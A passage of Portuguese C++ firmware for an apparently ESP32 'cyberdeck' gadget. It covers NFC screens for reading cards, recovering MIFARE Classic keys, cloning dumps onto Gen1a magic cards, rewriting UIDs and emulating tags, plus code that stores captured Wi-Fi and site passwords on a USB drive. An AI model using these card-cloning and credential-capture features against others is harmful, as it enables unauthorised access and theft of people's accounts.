  if (!nfcQtd) {
    centro(F_G, "nenhum cartão", 160, 96, TEXTO); centro(F_G, "guardado", 160, 116, TEXTO);
    centro(F_P, nfcErro[0] ? nfcErro : "toque em escanear", 160, 142, nfcErro[0] ? OLHO : MUDO);
    if (!nfcErro[0]) centro(F_P, "e encoste o cartão", 160, 160, MUDO);
    acao({8, 196, 304, 40}, "escanear", B_NFC_ESCANEA, C_NFC); return;
  }
  if (pagina >= paginasNfc()) pagina = 0;
  for (int i = 0; i < NFC_POR_PAG; i++) {
    int idx = nfcIndicePorOrdem(pagina * NFC_POR_PAG + i); if (idx < 0) break;
    const NfcGuardado &g = nfcGuardados[idx]; int y = 24 + i * 46; char u[30];
    botoes.push_back({{8, y, 304, 44}, B_NFC_ITEM + i}); if (apertado == B_NFC_ITEM + i) bloco(8, y, 304, 43, PAINEL);
    nfcp::hex(g.c, u); { char nm[24]; nomeGet(nfcHash(g), nm, sizeof nm); escreve(F_G, nm[0] ? nm : u, 12, y + 4, TEXTO, 236); }
    escreve(F_P, nfcp::tipo(g.c), 12, y + 22, MUDO, 236);
    if (g.paginas) { snprintf(t, sizeof t, "%u pág.", (unsigned)g.paginas); direita(F_P, t, 308, y + 15, OK); }
    else if (g.setoresTotal) { snprintf(t, sizeof t, "%u/%u set.", (unsigned)g.setoresOk, (unsigned)g.setoresTotal); direita(F_P, t, 308, y + 15, g.setoresOk == g.setoresTotal ? OK : OLHO); }
    else direita(F_P, "só UID", 308, y + 15, MUDO);
    bloco(12, y + 43, 296, 1, BORDA);
  }
  if (paginasNfc() > 1) {
    acao({8, 196, 196, 40}, nfcOk ? "escanear" : "sem leitor", B_NFC_ESCANEA, C_NFC, nfcOk);
    snprintf(t, sizeof t, "mais %d/%d", pagina + 1, paginasNfc()); acao({210, 196, 102, 40}, t, B_MAIS, C_NFC);
  } else acao({8, 196, 304, 40}, nfcOk ? "escanear" : "sem leitor", B_NFC_ESCANEA, C_NFC, nfcOk);
}
static void desenhaNfcEscanea(uint32_t ms) {
  static const char *N[] = {"Identificar cartão", "Ler MIFARE Classic", "Ler etiqueta NTAG", "Descobrir chaves"};
  char t[48]; cabeca(N[nfcFiltro], C_NFC);
  
  if (nfcModo == NM_LENDO) {
    nfcp::hex(nfcLendo.c, t); centro(F_G, t, 160, 40, TEXTO);
    bool lendo = nfcSub == L_READ || nfcSub == L_READ_R || nfcSub == U_READ || nfcSub == U_READ_R;
    if (dark.ativo) snprintf(t, sizeof t, "descobrindo chave %c", dark.tipoB ? 'B' : 'A');
    else if (lendo && nfcLendo.c.sak == 0) snprintf(t, sizeof t, "lendo páginas NTAG");
    else if (lendo) snprintf(t, sizeof t, "lendo setor %u de %u", (unsigned)min((int)nfcSetor + 1, (int)nfcLendo.setoresTotal), (unsigned)nfcLendo.setoresTotal);
    else snprintf(t, sizeof t, "testando chaves públicas");
    centro(F_P, t, 160, 64, MUDO);
    bloco(40, 88, 240, 12, BORDA); if (nfcLendo.setoresOk) bloco(40, 88, 240 * nfcLendo.setoresOk / nfcLendo.setoresTotal, 12, C_NFC);
    if (dark.ativo) {
      if (dark.testando) snprintf(t, sizeof t, "testando candidata %d/%d", darkCandidata + 1, max(1, (int)darkResultado));
      else if (darkCalculando) snprintf(t, sizeof t, "calculando chaves candidatas…");
      else snprintf(t, sizeof t, "coletando nonces do cartão");
    } else if (nfcLendo.c.sak == 0) snprintf(t, sizeof t, "%u páginas lidas", (unsigned)nfcLendo.paginas);
    else snprintf(t, sizeof t, "%u de %u setores lidos", (unsigned)nfcLendo.setoresOk, (unsigned)nfcLendo.setoresTotal);
    centro(F_P, t, 160, 112, MUDO);
  } else {
    centro(F_G, "encoste o cartão", 160, 56, TEXTO); centro(F_G, "no leitor", 160, 76, TEXTO);
    centro(F_P, "busca 14443-A e B", 160, 110, MUDO); centro(F_P, "os dados ficam guardados", 160, 130, MUDO);
  }
  acao({8, 196, 304, 40}, "cancelar", B_NFC_CANCELAR, MUDO);
}
static void desenhaNfcConfirma() {
  char t[48], u[30];
  if (nfcSel < 0 || nfcSel >= NFC_MAX_GUARDADOS) { cabeca("Cartão guardado", C_NFC); centro(F_G, "cartão não encontrado", 160, 110, TEXTO); acao({8, 196, 304, 40}, "voltar", B_NFC_CANCELAR, MUDO); return; }
  const NfcGuardado &g = nfcGuardados[nfcSel];
  if (nfcApagando) {
    cabeca("Apagar cartão?", C_NFC); nfcp::hex(g.c, u);
    centro(F_G, "Apagar este cartão?", 160, 44, TEXTO);
    centro(F_P, "UID", 160, 70, MUDO); centro(F_G, u, 160, 86, TEXTO);
    centro(F_P, "remove também do pendrive", 160, 112, MUDO);
    acao({8, 196, 150, 40}, "não", B_NFC_CANCELAR, MUDO);
    acao({162, 196, 150, 40}, "apagar", B_NFC_APAGA_OK, OLHO); return;
  }
  if (g.paginas) {
    char conteudo[160]; ndef::Tipo nt = ndef::decodificaCartao(g.dump, (size_t)g.paginas * 4, conteudo, sizeof conteudo);
    cabeca("Etiqueta NFC", C_NFC); nfcp::hex(g.c, u);
    { char nm[24]; nomeGet(nfcHash(g), nm, sizeof nm);
      if (nm[0]) { escreve(F_G, nm, 12, 26, TEXTO, 210); escreve(F_P, u, 12, 46, MUDO, 210); }
      else { escreve(F_P, "identificação (UID)", 12, 26, MUDO); escreve(F_G, u, 12, 42, TEXTO, 210); }
      direita(F_P, "renomear", 308, 28, OK); botoes.push_back({{228, 22, 84, 24}, B_RENOMEAR}); }
    bloco(12, 64, 296, 1, BORDA);
    escreve(F_P, "tipo", 12, 72, MUDO); escreve(F_G, nfcp::tipo(g.c), 60, 71, TEXTO, 110);
    snprintf(t, sizeof t, "%u", (unsigned)g.paginas); escreve(F_P, "páginas", 180, 72, MUDO); direita(F_G, t, 308, 71, TEXTO);
    if (nt == ndef::TEXTO || nt == ndef::URI || nt == ndef::VCARD) {
      const char *rot = nt == ndef::TEXTO ? "NDEF texto" : nt == ndef::URI ? "NDEF URL" : "NDEF contato";
      escreve(F_P, rot, 12, 104, MUDO);
      if (nt == ndef::VCARD) { char resumo[160]; ndef::resumoVCard(conteudo, resumo, sizeof resumo); textoQuebrado(F_P, resumo, 12, 122, 296, 2, 15, TEXTO); }
      else textoQuebrado(F_P, conteudo, 12, 122, 296, 2, 15, TEXTO);
    } else centro(F_P, "sem texto ou URL NDEF", 160, 122, MUDO);
    acao({8, 196, 73, 40}, "apagar", B_NFC_APAGA, OLHO);
    acao({85, 196, 73, 40}, "dados", B_NFC_DADOS, C_NFC, g.dump && g.paginas);
    acao({162, 196, 73, 40}, "exportar", B_NFC_EXPORTA, C_NFC);
    acao({239, 196, 73, 40}, "voltar", B_NFC_CANCELAR, MUDO); return;
  }
  bool completo = nfcp::totalBlocos(g.c) && g.dump && g.blocos && g.setoresOk == g.setoresTotal;
  bool temDump = g.dump && (g.paginas || g.blocos);
  cabeca(completo ? "Clonar cartão" : "Cartão guardado", C_NFC);
  centro(F_G, completo ? "Quer clonar este cartão?" : "Não dá para clonar", 160, 24, TEXTO);
  nfcp::hex(g.c, u); escreve(F_P, "UID", 12, 48, MUDO); escreve(F_G, u, 12, 64, TEXTO, 296);
  bloco(12, 86, 296, 1, BORDA);
  escreve(F_P, "tipo", 12, 92, MUDO); escreve(F_G, nfcp::tipo(g.c), 60, 91, TEXTO, 110);
  if (g.setoresTotal) snprintf(t, sizeof t, "%u/%u lidos", (unsigned)g.setoresOk, (unsigned)g.setoresTotal); else snprintf(t, sizeof t, "só UID");
  escreve(F_P, "setores", 180, 92, MUDO); direita(F_G, t, 308, 91, TEXTO);
  if (completo) {
    centro(F_P, "Gen1a: copia UID + dados · comum: só dados", 160, 116, MUDO);
    acao({8, 150, 73, 32}, "apagar", B_NFC_APAGA, OLHO);
    acao({85, 150, 73, 32}, "dados", B_NFC_DADOS, C_NFC);
    acao({162, 150, 73, 32}, "exportar", B_NFC_EXPORTA, C_NFC);
    acao({239, 150, 73, 32}, "não", B_NFC_CANCELAR, MUDO);
    acao({8, 192, 304, 42}, "clonar", B_NFC_CLONAR, C_NFC, nfcOk);
  } else {
    if (!g.setoresTotal) { centro(F_P, "Só UID e tipo foram guardados.", 160, 120, MUDO); centro(F_P, "Este cartão não lê a memória.", 160, 138, MUDO); }
    else { centro(F_P, "Leitura parcial: faltam chaves.", 160, 120, MUDO); centro(F_P, "Só os setores lidos foram guardados.", 160, 138, MUDO); }
    if (temDump) {
      acao({8, 196, 73, 40}, "apagar", B_NFC_APAGA, OLHO);
      acao({85, 196, 73, 40}, "dados", B_NFC_DADOS, C_NFC);
      acao({162, 196, 73, 40}, "exportar", B_NFC_EXPORTA, C_NFC);
      acao({239, 196, 73, 40}, "voltar", B_NFC_CANCELAR, MUDO);
    } else {
      acao({8, 196, 98, 40}, "apagar", B_NFC_APAGA, OLHO);
      acao({111, 196, 98, 40}, "exportar", B_NFC_EXPORTA, C_NFC);
      acao({214, 196, 98, 40}, "voltar", B_NFC_CANCELAR, MUDO);
    }
  }
}
static void desenhaNfcAlvo(uint32_t ms) {
  char t[56], u[30]; cabeca("Clonar", C_NFC);
  
  const NfcGuardado &g = nfcGuardados[nfcSel];
  if (nfcModo == NM_GRAVANDO) {
    bool gen1a = nfcMagico || nfcSub == C_MAGIA || nfcSub == C_MAGIA_R;
    centro(F_G, nfcVerificando ? "conferindo…" : gen1a && !nfcMagico ? "testando Gen1a…" : nfcMagico ? "gravando Gen1a" : "gravando comum", 160, 44, TEXTO);
    bloco(40, 74, 240, 12, BORDA); if (nfcProgresso) bloco(40, 74, min(240, 240 * nfcProgresso / g.blocos), 12, C_NFC);
    snprintf(t, sizeof t, "%d de %u blocos", min(nfcProgresso, (int)g.blocos), (unsigned)g.blocos); centro(F_P, t, 160, 98, MUDO);
    centro(F_P, gen1a ? "Gen1a: UID + dados" : "comum: só dados (UID fica)", 160, 120, MUDO);
  } else {
    centro(F_G, "encoste o cartão", 160, 54, TEXTO); centro(F_G, "de destino", 160, 74, TEXTO);
    if (nfcMesmo) centro(F_P, "tire o cartão original", 160, 108, OLHO);
    else { nfcp::hex(g.c, u); snprintf(t, sizeof t, "clonar %s", u); centro(F_P, t, 160, 108, MUDO); }
  }
  if (nfcModo != NM_GRAVANDO) acao({8, 196, 304, 40}, "cancelar", B_NFC_CANCELAR, MUDO);
}
static void formataUidTxt(const char *hex, char *out, size_t cap) {
  size_t n = strlen(hex), p = 0;
  for (size_t i = 0; i < n && p + 2 < cap; i++) {
    if (i && !(i % 2)) out[p++] = ' ';
    out[p++] = hex[i];
  }
  out[p] = 0;
}
static void formataUid4(const uint8_t u[4], char *out, size_t cap) {
  snprintf(out, cap, "%02X:%02X:%02X:%02X", u[0], u[1], u[2], u[3]);
}
static void desenhaNfcUid(uint32_t ms) {
  char t[72], u[24]; cabeca("Trocar identificação", C_NFC);
  if (nfcModo == NM_UID) {
    
    formataUid4(nfcUidNovo, u, sizeof u);
    bool magia = nfcSub == C_MAGIA || nfcSub == C_MAGIA_R;
    bool grava = nfcSub == C_MWRITE || nfcSub == C_MWRITE_R;
    bool confere = nfcSub == C_MVERIF || nfcSub == C_MVERIF_R;
    if (magia || grava || confere) {
      centro(F_G, magia ? "testando desbloqueio Gen1a…" : grava ? "gravando bloco 0 (UID)…" : "conferindo UID gravado…", 160, 44, TEXTO);
      snprintf(t, sizeof t, "UID alvo %s", u); centro(F_P, t, 160, 66, MUDO);
      bloco(40, 88, 240, 12, BORDA); if (grava || confere) bloco(40, 88, 240, 12, C_NFC);
      centro(F_P, grava ? "escrevendo o bloco 0" : confere ? "lendo o bloco 0 de volta" : "desbloqueando o cartão mágico", 160, 112, MUDO);
    } else {
      centro(F_G, "encoste o cartão Gen1a", 160, 54, TEXTO);
      snprintf(t, sizeof t, "UID alvo %s", u); centro(F_P, t, 160, 78, MUDO);
      centro(F_P, "o UID será gravado no bloco 0", 160, 104, MUDO);
      acao({8, 196, 304, 40}, "cancelar", B_NFC_CANCELAR, MUDO);
    }
    return;
  }
  escreve(F_P, "UID (8 dígitos hex)", 12, 24, MUDO);
  bool ap = apertado == B_NFC_UID_CAMPO;
  chapa(8, 40, 304, 46, ap ? TEXTO : PAINEL, ap ? TEXTO : MUDO, 6);
  if (nfcUidTxt[0]) {
    char vis[24]; formataUidTxt(nfcUidTxt, vis, sizeof vis);
    escreve(F_G, vis, 16, 54, ap ? FUNDO : TEXTO, 288);
  } else escreve(F_P, "toque para digitar", 16, 54, MUDO);
  botoes.push_back({{8, 40, 304, 46}, B_NFC_UID_CAMPO});
  if (nfcOk) {
    centro(F_P, "só MIFARE Classic Gen1a de UID 4 bytes", 160, 100, MUDO);
    centro(F_P, "grava e confere o bloco 0 (UID + BCC)", 160, 118, MUDO);
    centro(F_P, "use apenas em cartões seus", 160, 138, MUDO);
  } else centro(F_P, "leitor NFC não encontrado", 160, 106, OLHO);
  uint8_t tmp[4];
  acao({8, 196, 148, 40}, "limpar", B_NFC_UID_LIMPA, MUDO, nfcUidTxt[0] != 0);
  acao({164, 196, 148, 40}, "gravar", B_NFC_UID_GRAVA, C_NFC, nfcOk && nfca::leUidHex(nfcUidTxt, tmp));
}
static void desenhaNfcFim(uint32_t ms) {
  cabeca("Resultado", C_NFC);
  centro(F_G, nfcResTitulo, 160, 54, TEXTO);
  textoQuebrado(F_P, nfcResDetalhe, 12, 86, 296, 3, 15, MUDO);
  acao({8, 196, 304, 40}, "ok", B_NFC_OK, C_NFC);
}
static void desenhaNfcDados() {
  char t[64], u[30], lin[48]; cabeca("Dados do cartão", C_NFC);
  if (nfcSel < 0 || nfcSel >= NFC_MAX_GUARDADOS || !nfcGuardados[nfcSel].dump) {
    centro(F_G, "dados indisponíveis", 160, 100, MUDO); return;
  }
  const NfcGuardado &g = nfcGuardados[nfcSel];
  size_t bytes = g.paginas ? (size_t)g.paginas * 4 : (size_t)g.blocos * 16;
  if (bytes > nfcstore::MAX_DUMP) bytes = nfcstore::MAX_DUMP;
  int rows8 = (int)((bytes + 7) / 8); if (rows8 < 1) rows8 = 1;
  const int PP = 6; int totalPag = max(1, (rows8 + PP - 1) / PP);
  if (nfcDadosPag >= totalPag) nfcDadosPag = totalPag - 1;
  snprintf(t, sizeof t, "%u/%u", (unsigned)(nfcDadosPag + 1), (unsigned)totalPag);
  direita(F_P, t, 308, 3, MUDO);
  nfcp::hex(g.c, u);
  if (g.paginas) snprintf(t, sizeof t, "%s  %u pag.", u, (unsigned)g.paginas);
  else snprintf(t, sizeof t, "%s  %u blocos", u, (unsigned)g.blocos);
  escreve(F_P, t, 12, 22, MUDO, 296);
  static const char H[] = "0123456789ABCDEF";
  for (int i = 0; i < PP; i++) {
    int row = (int)nfcDadosPag * PP + i; if ((size_t)row * 8 >= bytes) break;
    int y = 40 + i * 24;
    char off[6]; snprintf(off, sizeof off, "%03X", (unsigned)(row * 8)); escreve(F_P, off, 12, y, MUDO);
    char hx[28], as[10]; int hp = 0, ap = 0;
    for (int b = 0; b < 8 && (size_t)(row * 8 + b) < bytes; b++) {
      uint8_t v = g.dump[row * 8 + b];
      hx[hp++] = H[v >> 4]; hx[hp++] = H[v & 15]; hx[hp++] = ' ';
      as[ap++] = (v >= 32 && v < 127) ? (char)v : '.';
    }
    hx[hp] = 0; as[ap] = 0;
    escreve(F_P, hx, 40, y, TEXTO); escreve(F_P, as, 252, y, OLHO);
  }
  acao({8, 196, 148, 40}, "anterior", B_MENOS, C_NFC, nfcDadosPag > 0);
  acao({164, 196, 148, 40}, "próximo", B_MAIS, C_NFC, (int)nfcDadosPag + 1 < totalPag);
}
static void desenhaNfcEmula(uint32_t ms) {
  char t[200], rot[48]; cabeca("Emular cartão NFC", C_NFC);
  bool ativo = nfcModo == NM_EMULA;
  
  if (nfcQtd && nfcEmOrdem < nfcQtd) snprintf(rot, sizeof rot, "UID emulado · cartão %d/%d", nfcEmOrdem + 1, nfcQtd);
  else snprintf(rot, sizeof rot, "UID emulado · padrão");
  centro(F_P, rot, 160, 40, MUDO); centro(F_G, nfcEmUidTxt, 160, 58, TEXTO);
  char prev[160] = "";
  if (nfcEmNdefDeCartao) {
    int i = nfcIndicePorOrdem(nfcEmOrdem); const NfcGuardado *g = i >= 0 ? &nfcGuardados[i] : nullptr;
    if (g && g->dump && g->paginas) {
      char conteudo[160]; ndef::Tipo nt = ndef::decodificaCartao(g->dump, (size_t)g->paginas * 4, conteudo, sizeof conteudo);
      if (nt == ndef::VCARD) ndef::resumoVCard(conteudo, prev, sizeof prev);
      else if (nt == ndef::TEXTO || nt == ndef::URI) snprintf(prev, sizeof prev, "%s", conteudo);
    }
    if (!prev[0]) snprintf(prev, sizeof prev, "NDEF do cartão (%u bytes)", (unsigned)nfcEmNdefLen);
  } else if (nfcNtagModo == NTAG_VCARD) { if (nfcVcardNome[0]) snprintf(prev, sizeof prev, "contato %s", nfcVcardNome); }
  else { const char *conteudo = nfcNtagModo == NTAG_TEXTO ? nfcNtagTexto : nfcNtagUrl; snprintf(prev, sizeof prev, "%s", conteudo); }
  snprintf(t, sizeof t, "NDEF: %s", prev[0] ? prev : "(vazio)");
  escreve(F_P, t, 12, 84, MUDO, 296);
  if (!nfcOk) centro(F_P, "leitor NFC não encontrado", 160, 120, OLHO);
  else if (nfcEmFalha) centro(F_P, "o PN532 não iniciou o modo cartão", 160, 120, OLHO);
  else if (ativo) {
    snprintf(t, sizeof t, "%lu APDUs · encoste o celular", (unsigned long)nfcEmApdus);
    centro(F_P, t, 160, 120, TEXTO);
  } else centro(F_P, "toque iniciar · usa o de Gravar NTAG", 160, 120, MUDO);
  if (ativo) acao({8, 196, 304, 40}, "parar emulação", B_NFC_EMULA, OLHO);
  else {
    acao({8, 196, 150, 40}, nfcQtd ? "trocar cartão" : "UID padrão", B_NFC_EMULA_TROCA, MUDO, nfcQtd > 0);
    acao({162, 196, 150, 40}, "iniciar emulação", B_NFC_EMULA, C_NFC, nfcOk);
  }
}
static void desenhaNfcGrava() {
  char t[96], prev[128] = ""; cabeca("Gravar etiqueta", C_NFC);
  bool ativo = nfcModo == NM_GRAVA_NTAG;
  const char *rot = nfcNtagModo == NTAG_URL ? "URL" : nfcNtagModo == NTAG_TEXTO ? "TEXTO" : "CONTATO";
  if (nfcNtagModo == NTAG_VCARD) {
    if (nfcVcardNome[0]) snprintf(prev, sizeof prev, "%s", nfcVcardNome);
    if (nfcVcardTel[0]) { size_t n = strlen(prev); snprintf(prev + n, sizeof prev - n, "%s%s", n ? " · " : "", nfcVcardTel); }
    if (nfcVcardEmail[0]) { size_t n = strlen(prev); snprintf(prev + n, sizeof prev - n, "%s%s", n ? " · " : "", nfcVcardEmail); }
  } else { const char *c = nfcNtagModo == NTAG_TEXTO ? nfcNtagTexto : nfcNtagUrl; snprintf(prev, sizeof prev, "%s", c); }
  escreve(F_P, rot, 12, 24, MUDO);
  bool ap = !ativo && apertado == B_NFC_NTAG_CAMPO;
  chapa(8, 38, 304, 42, ap ? TEXTO : PAINEL, ap ? TEXTO : MUDO, 6);
  if (prev[0]) textoQuebrado(ap ? F_G : F_P, prev, 14, 44, 292, 2, 15, ap ? FUNDO : TEXTO);
  else escreve(F_P, nfcNtagModo == NTAG_VCARD ? "toque para editar" : "toque para digitar", 14, 50, MUDO);
  if (!ativo) botoes.push_back({{8, 38, 304, 42}, B_NFC_NTAG_CAMPO});
  bloco(12, 86, 296, 1, BORDA);
  if (!nfcOk) centro(F_P, "leitor NFC não encontrado", 160, 120, OLHO);
  else if (ativo) {
    bool confere = nfcSub == G_VERIFY || nfcSub == G_VERIFY_R;
    centro(F_G, confere ? "conferindo gravação…" : "encoste o NTAG / Ultralight", 160, 100, TEXTO);
    if (nfcSub != G_POLL && nfcSub != G_POLL_R) {
      bloco(40, 124, 240, 12, BORDA);
      int feito = min((int)nfcNtagPag, (int)nfcNtagPaginas);
      if (nfcNtagPaginas) bloco(40, 124, 240 * feito / nfcNtagPaginas, 12, C_NFC);
      snprintf(t, sizeof t, "%u de %u páginas", (unsigned)feito, (unsigned)nfcNtagPaginas); centro(F_P, t, 160, 148, MUDO);
    } else centro(F_P, "aguardando um cartão NTAG…", 160, 130, MUDO);
    acao({8, 196, 304, 40}, "cancelar", B_NFC_CANCELAR, MUDO);
  } else {
    snprintf(t, sizeof t, "TLV: %u bytes (%u páginas)", (unsigned)nfcNtagLen, (unsigned)nfcNtagPaginas); centro(F_P, t, 160, 96, MUDO);
    const char *desc = nfcNtagModo == NTAG_URL ? "grava NDEF URL e confere" : nfcNtagModo == NTAG_TEXTO ? "grava NDEF texto e confere" : "grava NDEF contato e confere";
    centro(F_P, desc, 160, 114, MUDO);
    auto modo = [&](Ret r, const char *s, bool sel, int id) {
      chapa(r.x, r.y, r.w, r.h, apertado == id ? TEXTO : PAINEL, sel ? C_NFC : BORDA, 6);
      centro(F_G, s, r.x + r.w / 2, r.y + (r.h - 17) / 2, apertado == id ? FUNDO : sel ? TEXTO : MUDO);
      botoes.push_back({r, id});
    };
    modo({8, 140, 98, 30}, "URL", nfcNtagModo == NTAG_URL, B_NFC_NTAG_URL);
    modo({111, 140, 98, 30}, "texto", nfcNtagModo == NTAG_TEXTO, B_NFC_NTAG_TEXTO);
    modo({214, 140, 98, 30}, "contato", nfcNtagModo == NTAG_VCARD, B_NFC_NTAG_VCARD);
    acao({8, 196, 304, 40}, "gravar", B_NFC_NTAG_GRAVA, C_NFC, nfcNtagLen > 0);
  }
}
static void campoVcard(Ret r, const char *rot, const char *v, int id) {
  bool ap = apertado == id;
  chapa(r.x, r.y, r.w, r.h, ap ? TEXTO : PAINEL, ap ? TEXTO : MUDO, 6);
  escreve(F_P, rot, r.x + 6, r.y + 4, ap ? FUNDO : MUDO);
  escreve(F_G, v[0] ? v : "toque para digitar", r.x + 6, r.y + 18, ap ? FUNDO : v[0] ? TEXTO : MUDO, r.w - 12);
  botoes.push_back({r, id});
}
static void desenhaNfcVcard() {
  cabeca("Contato vCard", C_NFC);
  campoVcard({8, 26, 304, 38}, "NOME", nfcVcardNome, B_NFC_VCARD_NOME);
  campoVcard({8, 72, 304, 38}, "TELEFONE", nfcVcardTel, B_NFC_VCARD_TEL);
  campoVcard({8, 118, 304, 38}, "EMAIL", nfcVcardEmail, B_NFC_VCARD_EMAIL);
  acao({8, 194, 304, 42}, "gravar", B_NFC_VCARD_GRAVA, C_NFC, nfcVcardNome[0] != 0);
}
static bool usbPrepara();
static int usbUltimoErro();
static bool usbGrava(const char *caminho, const void *dados, size_t n);
static bool usbLer(const char *caminho, uint8_t *destino, size_t capacidade, size_t &lidos);
static bool usbRemove(const char *caminho);
#include "tela_pendrive.h"
#include "armazenamento_usb.h"
#include "capturas_tela.h"
static uint32_t sorteio() { return esp_random(); }
#include "tela_milhao.h"
#define MIL_PASTA "/cyberdeck/jogos"
static const char *milFalha = nullptr;                 // por que o jogo nao abriu
static void milFecha() { free(mil::T); mil::T = nullptr; }
static bool milNaoExiste() { return usbUltimoErro() == FR_NO_FILE || usbUltimoErro() == FR_NO_PATH; }
extern const uint8_t milArq[] asm("_binary_jogos_milhao_txt_start"), milArqFim[] asm("_binary_jogos_milhao_txt_end");   // jogos/milhao.txt vai dentro do firmware
static size_t milArqN() { return milArqFim - milArq - 1; }   // o embed_txtfiles acrescenta um zero
static bool milPoe(bool sempre = false) {              // dentro da sessao USB: o firmware grava o arquivo do jogo no pendrive
  size_t n = 0; if (!sempre) { if (usbTamanho(MIL_PASTA "/milhao.txt", n)) { if (n == milArqN()) return true; } else if (!milNaoExiste()) return false; }
  return usbGarantePasta(MIL_PASTA) && usbGravaAtomica(MIL_PASTA "/milhao.txt", milArq, milArqN());
}
static const char *milLe() {                           // dentro da sessao USB: conteudo e jogo salvo, de uma vez
  size_t n = milArqN(), k = 0; if (!milPoe()) return "não gravou o jogo no pendrive";
  if (!(mil::T = (mil::Tudo *)ps_calloc(1, sizeof(mil::Tudo) + n))) return "sem memória";
  mil::Tudo &t = *mil::T; if (!usbLer(MIL_PASTA "/milhao.txt", (uint8_t *)t.txt, n, k)) return "erro ao ler o pendrive";
  if (k != n || memcmp(t.txt, milArq, n)) { if (!milPoe(true)) return "não gravou o jogo no pendrive"; memcpy(t.txt, milArq, n); }   // estragado ou de outra versao: troca
  if (!mi::carrega(t.txt, n, t.d)) return "jogo com defeito";
  t.local = mil::L_INICIO; t.novo = -1; t.novoFoco = true; mi::Salvo a;
  for (const char *c : {MIL_PASTA "/milhao.sav", MIL_PASTA "/milhao.sav.bak", MIL_PASTA "/milhao.sav.tmp"}) {   // .bak e .tmp so sobram se a energia caiu no meio da troca
    if (usbTamanho(c, n)) { if (n != sizeof a) { t.erro = "o jogo salvo estava com defeito"; continue; } if (!usbLer(c, (uint8_t *)&a, sizeof a, k)) return "erro ao ler o jogo salvo"; if (mi::abre(a, k, t.d, t.j)) { t.temJogo = true; t.erro = nullptr; break; } t.erro = "o jogo salvo estava com defeito"; }
    else if (!milNaoExiste()) return "erro ao ler o jogo salvo";   // nunca oferece "comecar" por cima de um jogo que so nao deu para ler
  }
  return nullptr;
}
static void milAbre() {
  for (uint8_t tentativa = 0; tentativa < 2; tentativa++) {
    milFecha(); milFalha = penIniciaSessao();
    if (!milFalha) milFalha = penTerminaSessao(milLe());
    if (!milFalha) return;
    Serial.printf("milhao: %s (%d), tentativa %u\n", milFalha, usbUltimoErro(), tentativa + 1);
  }
  milFecha();
}
static void milGrava() {                               // salva ao fechar o dia, comecar e sair; aguarda a conclusao do USB
  for (uint8_t tentativa = 0; tentativa < 2; tentativa++) {
    mi::Salvo a; mi::empacota(a, mil::T->j); const char *e = penIniciaSessao();
    if (!e) { bool ok = usbGarantePasta(MIL_PASTA) && usbGravaAtomica(MIL_PASTA "/milhao.sav", &a, sizeof a); e = penTerminaSessao(ok ? nullptr : "não salvou no pendrive"); }
    mil::T->erro = e; if (!e) return;
    Serial.printf("milhao: %s (%d), tentativa %u\n", e, usbUltimoErro(), tentativa + 1);
  }
}
static void desenhaMilhao() {
  if (mil::T) { mil::desenha(); return; }
  cabeca("Do Zero ao Milhão", OLHO); centro(F_G, milFalha ? milFalha : "", 160, 92, OLHO);
  centro(F_P, "o jogo fica todo no pendrive.", 160, 122, MUDO); centro(F_P, "confira se ele está bem encaixado", 160, 138, MUDO); acao({8, 182, 304, 50}, "tentar de novo", mil::SIM, MUDO);
}

static bool credPersiste(const Credencial &c) {
  size_t n = credstore::codifica(c, credLinhaPersist, sizeof credLinhaPersist);
  if (!n) { credErro = "credencial excede o formato"; return false; }
  const char *e = penIniciaSessao();
  if (!e && !usbPrepara()) e = "falha ao criar /cyberdeck";
  if (!e && !usbAnexa("/cyberdeck/credenciais/capturas.jsonl", credLinhaPersist, n)) e = "falha ao salvar credencial";
  e = penTerminaSessao(e); credErro = e;
  if (!e) credCarregado = true;
  Serial.printf("credencial: %s\n", e ? e : "salva no pendrive");
  return !e;
}

struct CredLeitura {
  char linha[credstore::LINHA_MAX]; size_t n = 0; bool longa = false; unsigned invalidas = 0;
};
static void credLinha(CredLeitura &l, bool terminada) {
  if (l.longa) { if (terminada) l.longa = false; l.n = 0; return; }
  if (l.n) {
    Credencial r = {};
    if (credstore::analisa(l.linha, l.n, r)) guardaCredencialMemoria(r.ssid, r.usuario, r.senha, r.site, r.fonte, r.quando, true);
    else if (terminada) l.invalidas++;
  }
  l.n = 0;
}
static bool credRecebe(const uint8_t *dados, size_t n, void *contexto) {
  CredLeitura &l = *(CredLeitura *)contexto;
  for (size_t i = 0; i < n; i++) {
    if (l.longa) { if (dados[i] == '\n') { l.longa = false; l.n = 0; } continue; }
    if (dados[i] == '\n') { credLinha(l, true); continue; }
    if (l.n >= sizeof l.linha) { l.longa = true; l.n = 0; l.invalidas++; continue; }
    l.linha[l.n++] = dados[i];
  }
  return true;
}
static void credCarrega() {
  if (credCarregado || credQtd) return;
  const char *e = penIniciaSessao();
  if (!e && !usbPrepara()) e = "falha ao criar /cyberdeck";
  if (!e && !usbAnexa("/cyberdeck/credenciais/capturas.jsonl", nullptr, 0)) e = "falha ao abrir o histórico";
  CredLeitura l;
  if (!e && !usbLerBlocos("/cyberdeck/credenciais/capturas.jsonl", credRecebe, &l)) e = "falha ao ler credenciais";
  if (!e) {
    if (l.n) credLinha(l, false);
    credCarregado = true; credErro = "";
    if (l.invalidas) credErro = "registros inválidos ignorados";
  }
  e = penTerminaSessao(e); if (e) credErro = e;
  Serial.printf("credenciais: %u recentes%s%s\n", (unsigned)credQtd, e ? ", " : "", e ? e : "");
}
static bool credMesma(const Credencial &a, const Credencial &b) {
  return a.quando == b.quando && a.fonte == b.fonte && !strcmp(a.ssid, b.ssid) &&
         !strcmp(a.usuario, b.usuario) && !strcmp(a.senha, b.senha) && !strcmp(a.site, b.site);
}
static void credRemoveIdx(uint8_t idx) {
  if (idx >= CRED_MAX || !credQtd) return;
  Credencial tmp[CRED_MAX]; uint8_t q = 0;
  for (uint8_t k = 0; k < credQtd; k++) { int j = credIndicePorOrdem(k); if (j == idx || j < 0) continue; tmp[q++] = credRing[j]; }
  memset(credRing, 0, sizeof credRing);
  for (uint8_t k = 0; k < q; k++) credRing[q - 1 - k] = tmp[k];
  credPos = q % CRED_MAX; credQtd = q;
}
struct CredFiltro { Credencial alvo; char linha[credstore::LINHA_MAX + 1]; size_t n = 0, bytes = 0; bool longa = false, erro = false; };
static bool credFiltroAnexa(CredFiltro &f, const char *d, size_t n) {
  static const char *ARQ = "/cyberdeck/credenciais/.apagar";
  if (f.erro) return false;
  if (n && !usbAnexa(ARQ, d, n)) { f.erro = true; return false; }
  f.bytes += n; return true;
}
static bool credFiltroRecebe(const uint8_t *d, size_t n, void *ctx) {
  CredFiltro &f = *(CredFiltro *)ctx;
  for (size_t i = 0; i < n && !f.erro; i++) {
    char c = (char)d[i];
